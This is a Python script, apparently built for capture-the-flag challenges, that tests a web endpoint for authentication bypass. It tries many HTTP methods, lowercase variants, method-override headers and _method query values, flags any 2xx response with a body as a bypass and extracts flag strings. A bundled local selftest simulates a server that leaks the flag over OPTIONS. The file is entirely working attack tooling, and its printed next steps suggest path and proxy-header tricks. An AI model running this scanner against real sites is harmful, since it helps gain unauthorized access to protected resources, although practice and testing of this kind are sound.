#!/usr/bin/env python3
"""method_matrix —— HTTP 方法鉴权绕过矩阵(单文件,标准库)。

定位:鉴权中间件常只挂在 GET/POST 上,OPTIONS/HEAD/TRACE/PUT/PATCH 漏挂;
或前端代理按方法分流。人工只会试 GET/POST,一看到 401 就判"要密码"。
本工具一次跑完:9 种方法 × 大小写 × 方法覆盖头 × 查询覆盖参数,
按"是否拿到内容(而非 401/403/405)"排序并抓 flag。

判定:
  BYPASS   状态与基线(401/403)不同,且正文非空 → 候选
  BLOCKED  与基线同签名
  EMPTY    200 但正文为空(HEAD 之类)

用法:
  method_matrix.py probe --url 'http://h/index.php'
  method_matrix.py probe --url 'http://h/' --cookie 'session=abc' --baseline-code 401
退出码:0=有 BYPASS;1=全 BLOCKED;2=连通失败。
"""
import argparse
import hashlib
import sys
import urllib.error
import urllib.request

UA = "Mozilla/5.0 (method_matrix)"
METHODS = ["GET", "POST", "HEAD", "OPTIONS", "PUT", "DELETE", "PATCH", "TRACE",
           "PROPFIND", "CONNECT"]
OVERRIDES = ["X-HTTP-Method-Override", "X-Method-Override", "X-HTTP-Method",
             "_method", "method"]


def req(url, method, headers, data=None, timeout=8):
    h = {"User-Agent": UA}
    h.update(headers)
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        resp = urllib.request.urlopen(r, timeout=timeout)
        return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:  # noqa: BLE001
        return -1, f"__ERR__ {type(e).__name__}".encode()


def sig(st, b):
    return (st, len(b), hashlib.sha1(b[:4096]).hexdigest()[:10])


def brief(b, n=80):
    t = b.decode("utf-8", "replace")
    t = " ".join(t.split())
    return t[:n]


def cmd_probe(cfg):
    h = {}
    if cfg.cookie:
        h["Cookie"] = cfg.cookie
    base_st, base_body = req(cfg.url, "GET", h, timeout=cfg.timeout)
    if base_st < 0:
        print(f"[-] 基线请求失败: {brief(base_body)}", file=sys.stderr)
        return 2
    base = sig(base_st, base_body)
    blocked_codes = {cfg.baseline_code} if cfg.baseline_code else {401, 403}
    print(f"== 基线 GET: {base}  {brief(base_body, 60)}")
    print(f"== 判定: 状态不在 {sorted(blocked_codes)} 且正文非空 → BYPASS\n")
    rows = []
    for m in METHODS:
        st, b = req(cfg.url, m, h, timeout=cfg.timeout)
        rows.append((m, st, len(b), b))
    for m in ("get", "options", "post"):
        st, b = req(cfg.url, m.upper(), h, timeout=cfg.timeout)
        rows.append((m + "(lower→upper)", st, len(b), b))
    # 方法覆盖头:用 GET 请求但头里声明别的方法
    for ov in OVERRIDES:
        for val in ("OPTIONS", "PUT", "PATCH", "TRACE"):
            hh = dict(h)
            if ov.startswith("X-"):
                hh[ov] = val
                st, b = req(cfg.url, "GET", hh, timeout=cfg.timeout)
            else:
                continue
            rows.append((f"GET+{ov}:{val}", st, len(b), b))
    # 查询参数覆盖
    for val in ("OPTIONS", "PUT"):
        sep = "&" if "?" in cfg.url else "?"
        st, b = req(f"{cfg.url}{sep}_method={val}", "GET", h, timeout=cfg.timeout)
        rows.append((f"?_method={val}", st, len(b), b))

    seen = {}
    bypass = []
    for label, st, ln, b in rows:
        s = sig(st, b)
        key = s
        if key in seen and seen[key] != label:
            continue
        seen[key] = label
        import re
        fl = re.findall(r"flag\{[^}]*\}", b.decode("utf-8", "replace"))
        # 只有真正拿到 2xx 内容才算绕过;405/501/400 只是"这个方法不被接受"
        ok = (200 <= st < 300) and ln > 0
        tag = ("BYPASS" if ok else
               "BLOCKED" if st in blocked_codes else
               "REJECTED" if st in (400, 405, 406, 501) else "EMPTY/OTHER")
        line = f"  {tag:11s} {label:24s} HTTP {st:<4} len={ln:<7} {brief(b, 55)}"
        if fl:
            line += f"  FLAG={fl[0]}"
        print(line)
        if ok:
            bypass.append((label, st, len(b), fl[0] if fl else ""))
    print()
    if bypass:
        print(f"[+] BYPASS {len(bypass)} 条: {[x[0] for x in bypass]}")
        print("    下一步:把该方法用于所有受保护端点(不只首页),中间件常按路径分别挂。")
        return 0
    print("[-] 全部被拦。下一步:① 试路径变体(/index.php/、//index.php、/./index.php);")
    print("          ② 试 Host/X-Forwarded-For 等代理信任头;③ 确认不是 IP 白名单题。")
    return 1


def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    FLAG = "flag{selftest-method}"

    class H(BaseHTTPRequestHandler):
        def _do(self, m):
            if m == "OPTIONS":
                body, code = f"Congratulations, here is the flag: {FLAG}".encode(), 200
            elif m in ("GET", "POST"):
                body, code = b"Unauthorized", 401
            else:
                body, code = b"Method Not Allowed", 405
            self.send_response(code)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if m != "HEAD":
                self.wfile.write(body)

        def do_GET(self):
            self._do("GET")

        def do_POST(self):
            self._do("POST")

        def do_HEAD(self):
            self._do("HEAD")

        def do_OPTIONS(self):
            self._do("OPTIONS")

        def do_PUT(self):
            self._do("PUT")

        def do_DELETE(self):
            self._do("DELETE")

        def do_PATCH(self):
            self._do("PATCH")

        def do_TRACE(self):
            self._do("TRACE")

        def do_PROPFIND(self):
            self._do("PROPFIND")

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    cfg = argparse.Namespace(url=f"http://127.0.0.1:{port}/index.php", cookie="",
                             baseline_code=401, timeout=5)
    print("== probe")
    rc = cmd_probe(cfg)
    srv.shutdown()
    ok = rc == 0
    print(f"\n[{'PASS' if ok else 'FAIL'}] 应用 401 但 OPTIONS 放行 → 应报 BYPASS 并抓到 flag")
    print(f"selftest {'OK' if ok else 'FAILED'} (1/1)")
    return 0 if ok else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="HTTP 方法鉴权绕过矩阵")
    sub = ap.add_subparsers(dest="cmd")
    p = sub.add_parser("probe")
    p.add_argument("--url", required=True)
    p.add_argument("--cookie", default="")
    p.add_argument("--baseline-code", type=int, default=None,
                   help="把该状态码视为被拦(默认 401/403)")
    p.add_argument("--timeout", type=float, default=8)
    a = ap.parse_args()
    if a.cmd != "probe":
        ap.print_help()
        return 2
    return cmd_probe(a)


if __name__ == "__main__":
    sys.exit(main())
